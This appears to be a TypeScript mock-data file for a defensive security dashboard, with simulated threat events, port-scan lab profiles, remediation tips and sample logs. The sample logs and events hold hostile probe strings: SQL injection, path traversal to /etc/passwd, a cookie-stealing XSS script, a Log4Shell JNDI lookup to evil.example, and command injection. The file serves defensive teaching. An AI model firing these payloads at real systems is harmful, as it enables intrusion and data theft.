import type { PortScanResult, ThreatEvent, TrafficPoint } from '../types';

export const INITIAL_TRAFFIC_SERIES: TrafficPoint[] = [
  { time: '00:00', total: 1420, blocked: 120, suspicious: 185 },
  { time: '02:00', total: 1180, blocked: 95, suspicious: 140 },
  { time: '04:00', total: 980, blocked: 110, suspicious: 162 },
  { time: '06:00', total: 1340, blocked: 145, suspicious: 210 },
  { time: '08:00', total: 2190, blocked: 230, suspicious: 340 },
  { time: '10:00', total: 2840, blocked: 312, suspicious: 488 },
  { time: '12:00', total: 3120, blocked: 428, suspicious: 615 },
  { time: '14:00', total: 2960, blocked: 390, suspicious: 540 },
  { time: '16:00', total: 3410, blocked: 512, suspicious: 720 },
  { time: '18:00', total: 2780, blocked: 334, suspicious: 465 },
  { time: '20:00', total: 2290, blocked: 268, suspicious: 380 },
  { time: '22:00', total: 1890, blocked: 194, suspicious: 275 },
];

export const ATTACK_VECTOR_BREAKDOWN = [
  { name: 'Credential Stuffing', count: 482, color: '#f43f5e' },
  { name: 'SQL Injection', count: 296, color: '#f97316' },
  { name: 'Port Scanning', count: 614, color: '#38bdf8' },
  { name: 'API Abuse / Scraping', count: 358, color: '#eab308' },
  { name: 'XSS Probes', count: 184, color: '#8b5cf6' },
  { name: 'Malware C2', count: 72, color: '#10b981' },
];

export const GEO_THREATS = [
  { country: 'United States', code: 'US', events: 1842, pct: 28 },
  { country: 'Germany', code: 'DE', events: 1126, pct: 17 },
  { country: 'Netherlands', code: 'NL', events: 940, pct: 14 },
  { country: 'Russia', code: 'RU', events: 785, pct: 12 },
  { country: 'China', code: 'CN', events: 690, pct: 11 },
  { country: 'Brazil', code: 'BR', events: 520, pct: 8 },
  { country: 'Other', code: 'GL', events: 657, pct: 10 },
];

export const INITIAL_THREAT_EVENTS: ThreatEvent[] = [
  {
    id: 'evt-101',
    timestamp: '21:41:08',
    severity: 'critical',
    type: 'SQL Injection Attempt',
    sourceIp: '185.220.101.44',
    country: 'DE',
    target: '/api/v2/users?id=1 UNION SELECT',
    protocol: 'HTTPS',
    action: 'Blocked',
    summary: 'WAF signature 942100 matched stacked UNION SELECT injection on customer query endpoint.',
  },
  {
    id: 'evt-102',
    timestamp: '21:39:42',
    severity: 'high',
    type: 'SSH Brute Force Burst',
    sourceIp: '45.148.10.172',
    country: 'NL',
    target: 'prod-bastion-01:22',
    protocol: 'SSH',
    action: 'Quarantined',
    summary: '148 failed public-key/password attempts against root and ubuntu accounts in 90 seconds.',
  },
  {
    id: 'evt-103',
    timestamp: '21:37:19',
    severity: 'high',
    type: 'JWT Algorithm Confusion',
    sourceIp: '103.82.19.61',
    country: 'SG',
    target: '/api/v2/billing/invoices',
    protocol: 'HTTPS',
    action: 'Blocked',
    summary: 'Rejected forged token declaring alg:"none" against HMAC-verified endpoint.',
  },
  {
    id: 'evt-104',
    timestamp: '21:35:05',
    severity: 'medium',
    type: 'Distributed Port Sweep',
    sourceIp: '198.51.100.24',
    country: 'US',
    target: 'edge-gw-02 (10.0.4.1)',
    protocol: 'TCP',
    action: 'Mitigated',
    summary: 'SYN scan targeting 22, 80, 443, 3306, 5432, 6379, and 8080 dropped by perimeter ACL.',
  },
  {
    id: 'evt-105',
    timestamp: '21:32:51',
    severity: 'medium',
    type: 'Sensitive Dotfile Probe',
    sourceIp: '91.199.212.52',
    country: 'RU',
    target: '/.env.production',
    protocol: 'HTTPS',
    action: 'Blocked',
    summary: 'Automated scanner requested environment secrets and /.git/config paths.',
  },
  {
    id: 'evt-106',
    timestamp: '21:30:12',
    severity: 'low',
    type: 'TLS 1.0 Handshake Refused',
    sourceIp: '203.0.113.88',
    country: 'BR',
    target: 'cdn-edge-sa-01:443',
    protocol: 'TLS',
    action: 'Alerted',
    summary: 'Deprecated TLS 1.0 client hello rejected per baseline cryptographic policy.',
  },
  {
    id: 'evt-107',
    timestamp: '21:28:04',
    severity: 'critical',
    type: 'Log4Shell JNDI Probe',
    sourceIp: '192.0.2.155',
    country: 'CN',
    target: '/api/v1/search (User-Agent)',
    protocol: 'HTTPS',
    action: 'Blocked',
    summary: 'Detected ${jndi:ldap://...} payload inside User-Agent header.',
  },
];

export const SIMULATED_EVENT_POOL: Omit<ThreatEvent, 'id' | 'timestamp'>[] = [
  {
    severity: 'high',
    type: 'Credential Stuffing Spike',
    sourceIp: '194.169.175.14',
    country: 'NL',
    target: '/auth/oauth/token',
    protocol: 'HTTPS',
    action: 'Blocked',
    summary: 'Automated login wave exceeding 120 req/min using breached email/password pairs.',
  },
  {
    severity: 'medium',
    type: 'API Rate Limit Exceeded',
    sourceIp: '172.64.155.12',
    country: 'US',
    target: '/api/v2/export',
    protocol: 'HTTPS',
    action: 'Mitigated',
    summary: 'Client IP triggered sliding-window burst cap (429 Too Many Requests).',
  },
  {
    severity: 'critical',
    type: 'Path Traversal Probe',
    sourceIp: '89.248.165.72',
    country: 'DE',
    target: '/files?name=../../../../etc/passwd',
    protocol: 'HTTPS',
    action: 'Blocked',
    summary: 'Blocked attempt to escape web root directory using encoded dot-dot sequences.',
  },
  {
    severity: 'low',
    type: 'Outbound DNS Anomaly',
    sourceIp: '10.14.2.48',
    country: 'INT',
    target: 'dns-resolver-01:53',
    protocol: 'UDP',
    action: 'Alerted',
    summary: 'Unusually long TXT query observed; flagged for SOC triage.',
  },
  {
    severity: 'high',
    type: 'XSS Script Injection',
    sourceIp: '154.213.184.9',
    country: 'GB',
    target: '/support/tickets',
    protocol: 'HTTPS',
    action: 'Blocked',
    summary: 'Neutralized inline <script> and onerror event handler payload in form body.',
  },
];

export interface LabProfile {
  id: string;
  name: string;
  host: string;
  description: string;
  environment: string;
  ports: PortScanResult[];
}

export const PORT_LAB_PROFILES: LabProfile[] = [
  {
    id: 'prod-web-01',
    name: 'prod-web-01 (Hardened Edge)',
    host: '10.20.4.15',
    description: 'Public-facing Nginx reverse proxy behind WAF and firewall ACLs.',
    environment: 'Production DMZ',
    ports: [
      { port: 22, status: 'filtered', service: 'SSH', latencyMs: 420, risk: 'low', note: 'Restricted to VPN CIDR only.', remediation: 'Maintain Bastion/WireGuard restriction & key-only auth.' },
      { port: 80, status: 'open', service: 'HTTP', banner: 'nginx (301 → HTTPS)', latencyMs: 18, risk: 'low', note: 'Redirects immediately to TLS 1.3.', remediation: 'Ensure HSTS preload is active.' },
      { port: 443, status: 'open', service: 'HTTPS', banner: 'TLS 1.3 / nginx', latencyMs: 22, risk: 'info', note: 'Primary encrypted ingress.', remediation: 'Monitor certificate expiry and cipher suites.' },
      { port: 3306, status: 'closed', service: 'MySQL', latencyMs: 14, risk: 'info', note: 'Properly isolated on private subnet.', remediation: 'No action required.' },
      { port: 5432, status: 'closed', service: 'PostgreSQL', latencyMs: 15, risk: 'info', note: 'Not exposed on DMZ interface.', remediation: 'No action required.' },
      { port: 6379, status: 'closed', service: 'Redis', latencyMs: 12, risk: 'info', note: 'Private cache tier only.', remediation: 'No action required.' },
      { port: 8080, status: 'filtered', service: 'HTTP Proxy', latencyMs: 410, risk: 'low', note: 'Internal health check port filtered.', remediation: 'Bind admin endpoints strictly to 127.0.0.1.' },
      { port: 27017, status: 'closed', service: 'MongoDB', latencyMs: 14, risk: 'info', note: 'Closed at host firewall.', remediation: 'No action required.' },
    ],
  },
  {
    id: 'legacy-app',
    name: 'legacy-erp-02 (Misconfigured Lab)',
    host: '192.168.56.104',
    description: 'Practice target representing an unhardened internal server with exposed services.',
    environment: 'Training Lab',
    ports: [
      { port: 21, status: 'open', service: 'FTP', banner: 'vsftpd 2.3.4', latencyMs: 28, risk: 'critical', note: 'Cleartext credentials & outdated vulnerable daemon.', remediation: 'Disable FTP and migrate immediately to SFTP (SSH).' },
      { port: 22, status: 'open', service: 'SSH', banner: 'OpenSSH 7.4p1', latencyMs: 21, risk: 'medium', note: 'Outdated SSH build exposed broadly.', remediation: 'Upgrade OpenSSH, disable root/password auth, add Fail2ban.' },
      { port: 23, status: 'open', service: 'Telnet', banner: 'Linux telnetd', latencyMs: 19, risk: 'critical', note: 'Transmits commands and passwords in plaintext.', remediation: 'Remove Telnet completely and use SSH over VPN.' },
      { port: 80, status: 'open', service: 'HTTP', banner: 'Apache/2.4.29 (Ubuntu)', latencyMs: 17, risk: 'high', note: 'Unencrypted admin login served with version banner.', remediation: 'Enforce HTTPS, hide ServerTokens, upgrade Apache.' },
      { port: 445, status: 'open', service: 'SMB', banner: 'Samba smbd 4.6', latencyMs: 31, risk: 'critical', note: 'Exposed SMB increases lateral movement & ransomware risk.', remediation: 'Block TCP 445 at perimeter and segment internal shares.' },
      { port: 3306, status: 'open', service: 'MySQL', banner: 'MySQL 5.7.31', latencyMs: 26, risk: 'critical', note: 'Database directly reachable over network.', remediation: 'Bind to private IP/localhost and require mTLS/firewall ACL.' },
      { port: 3389, status: 'open', service: 'RDP', banner: 'MS Terminal Services', latencyMs: 35, risk: 'high', note: 'Common brute-force and ransomware entry point.', remediation: 'Place behind VPN/Zero Trust gateway with MFA.' },
      { port: 6379, status: 'open', service: 'Redis', banner: 'Redis 5.0 (no auth)', latencyMs: 12, risk: 'critical', note: 'Unauthenticated Redis allows data dump or RCE.', remediation: 'Enable ACL/requirepass, bind 127.0.0.1, disable dangerous cmds.' },
    ],
  },
  {
    id: 'k8s-worker',
    name: 'dev-k8s-node (Developer Cluster)',
    host: '10.42.0.18',
    description: 'Staging Kubernetes node running observability and API services.',
    environment: 'Staging',
    ports: [
      { port: 22, status: 'filtered', service: 'SSH', latencyMs: 390, risk: 'low', note: 'Access via Teleport / bastion.', remediation: 'Enforce short-lived SSH certificates.' },
      { port: 443, status: 'open', service: 'HTTPS', banner: 'Ingress NGINX', latencyMs: 14, risk: 'info', note: 'Cluster ingress controller.', remediation: 'Enforce network policies and WAF rules.' },
      { port: 3000, status: 'open', service: 'Grafana/Node', banner: 'Grafana OSS', latencyMs: 24, risk: 'medium', note: 'Dashboard port open inside staging VPC.', remediation: 'Put behind SSO reverse proxy with RBAC.' },
      { port: 5432, status: 'filtered', service: 'PostgreSQL', latencyMs: 410, risk: 'low', note: 'Restricted via K8s NetworkPolicy.', remediation: 'Continue using least-privilege service accounts.' },
      { port: 8080, status: 'open', service: 'HTTP Proxy', banner: 'Dev API Gateway', latencyMs: 19, risk: 'medium', note: 'Plaintext staging API exposed internally.', remediation: 'Enable internal TLS (mTLS) via service mesh.' },
      { port: 9200, status: 'open', service: 'Elasticsearch', banner: 'ES 8.11 (TLS off)', latencyMs: 29, risk: 'high', note: 'Search cluster exposed without TLS.', remediation: 'Enable xpack.security TLS and restrict to app pods.' },
    ],
  },
];

export const SAMPLE_LOGS = {
  mixed: `2026-12-18T21:14:02Z 185.220.101.44 "GET /api/v2/users?id=1 UNION SELECT null,password_hash FROM users HTTP/1.1" 403 "Mozilla/5.0"
2026-12-18T21:14:09Z 45.148.10.172 sshd[4821]: Failed password for invalid user admin from 45.148.10.172 port 52341 ssh2
2026-12-18T21:14:11Z 45.148.10.172 sshd[4821]: Failed password for root from 45.148.10.172 port 52341 ssh2
2026-12-18T21:14:13Z 45.148.10.172 sshd[4821]: Failed password for root from 45.148.10.172 port 52341 ssh2
2026-12-18T21:14:15Z 45.148.10.172 sshd[4821]: Failed password for ubuntu from 45.148.10.172 port 52341 ssh2
2026-12-18T21:14:22Z 10.0.1.24 "GET /health HTTP/1.1" 200 "kube-probe/1.29"
2026-12-18T21:14:28Z 91.199.212.52 "GET /.env HTTP/1.1" 404 "python-requests/2.31.0"
2026-12-18T21:14:33Z 89.248.165.72 "GET /download?file=../../../../etc/passwd HTTP/1.1" 403 "curl/8.1.2"
2026-12-18T21:14:40Z 154.213.184.9 "POST /comments HTTP/1.1" 400 body="<script>alert(document.cookie)</script>"
2026-12-18T21:14:47Z 192.0.2.155 "GET /search HTTP/1.1" 403 "User-Agent: \${jndi:ldap://evil.example/a}"
2026-12-18T21:14:55Z 198.51.100.24 kernel: [UFW BLOCK] IN=eth0 SRC=198.51.100.24 DST=10.0.4.1 PROTO=TCP DPT=3306
2026-12-18T21:15:02Z 10.2.4.15 sudo: appuser : 3 incorrect password attempts ; TTY=pts/0 ; USER=root ; COMMAND=/bin/cat /etc/shadow
2026-12-18T21:15:11Z 172.16.8.10 "GET /api/v2/reports HTTP/1.1" 500 Internal Server Error
2026-12-18T21:15:18Z 203.0.113.5 "GET /static/app.js HTTP/1.1" 200 "Mozilla/5.0"`,
  ssh: `Dec 18 20:01:12 bastion-01 sshd[1209]: Accepted publickey for ops from 10.0.5.12 port 51022 ssh2
Dec 18 20:02:44 bastion-01 sshd[1291]: Failed password for invalid user postgres from 194.169.175.14 port 44120 ssh2
Dec 18 20:02:46 bastion-01 sshd[1291]: Failed password for invalid user oracle from 194.169.175.14 port 44120 ssh2
Dec 18 20:02:48 bastion-01 sshd[1291]: Failed password for root from 194.169.175.14 port 44120 ssh2
Dec 18 20:02:50 bastion-01 sshd[1291]: Failed password for root from 194.169.175.14 port 44120 ssh2
Dec 18 20:03:05 bastion-01 sudo: deploy : user not in sudoers ; TTY=pts/1 ; COMMAND=/usr/bin/vim /etc/ssh/sshd_config`,
  web: `185.220.101.44 - - [18/Dec/2026:21:05:11 +0000] "GET /login?user=admin' OR '1'='1 HTTP/1.1" 403 182 "-" "sqlmap/1.7.8"
198.51.100.41 - - [18/Dec/2026:21:05:14 +0000] "GET /.git/config HTTP/1.1" 403 162 "-" "nikto/2.5.0"
198.51.100.41 - - [18/Dec/2026:21:05:16 +0000] "GET /wp-login.php HTTP/1.1" 404 146 "-" "nikto/2.5.0"
192.0.2.88 - - [18/Dec/2026:21:05:20 +0000] "GET /api/products?sort=price;cat+/etc/passwd HTTP/1.1" 400 94 "-" "curl/7.88.1"
203.0.113.10 - - [18/Dec/2026:21:05:25 +0000] "GET /index.html HTTP/1.1" 200 4120 "-" "Mozilla/5.0"`,
};

export const SAMPLE_PACKAGE_JSON = `{
  "name": "acme-portal",
  "version": "1.4.0",
  "dependencies": {
    "express": "4.18.1",
    "lodash": "4.17.19",
    "axios": "1.5.1",
    "crypto-js": "4.1.1",
    "dompurify": "3.0.8",
    "pg": "8.11.3",
    "react": "19.1.0"
  },
  "devDependencies": {
    "vite": "6.3.5",
    "typescript": "5.8.3"
  }
}`;

export const SAMPLE_HEADERS_WEAK = `HTTP/1.1 200 OK
Server: Apache/2.4.49 (Ubuntu)
X-Powered-By: Express
Content-Type: text/html; charset=utf-8
Cache-Control: no-store`;

export const SAMPLE_HEADERS_STRONG = `HTTP/1.1 200 OK
Server: edge
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload
Content-Security-Policy: default-src 'self'; script-src 'self'; object-src 'none'; frame-ancestors 'none'; base-uri 'self'
X-Content-Type-Options: nosniff
X-Frame-Options: DENY
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=()`;
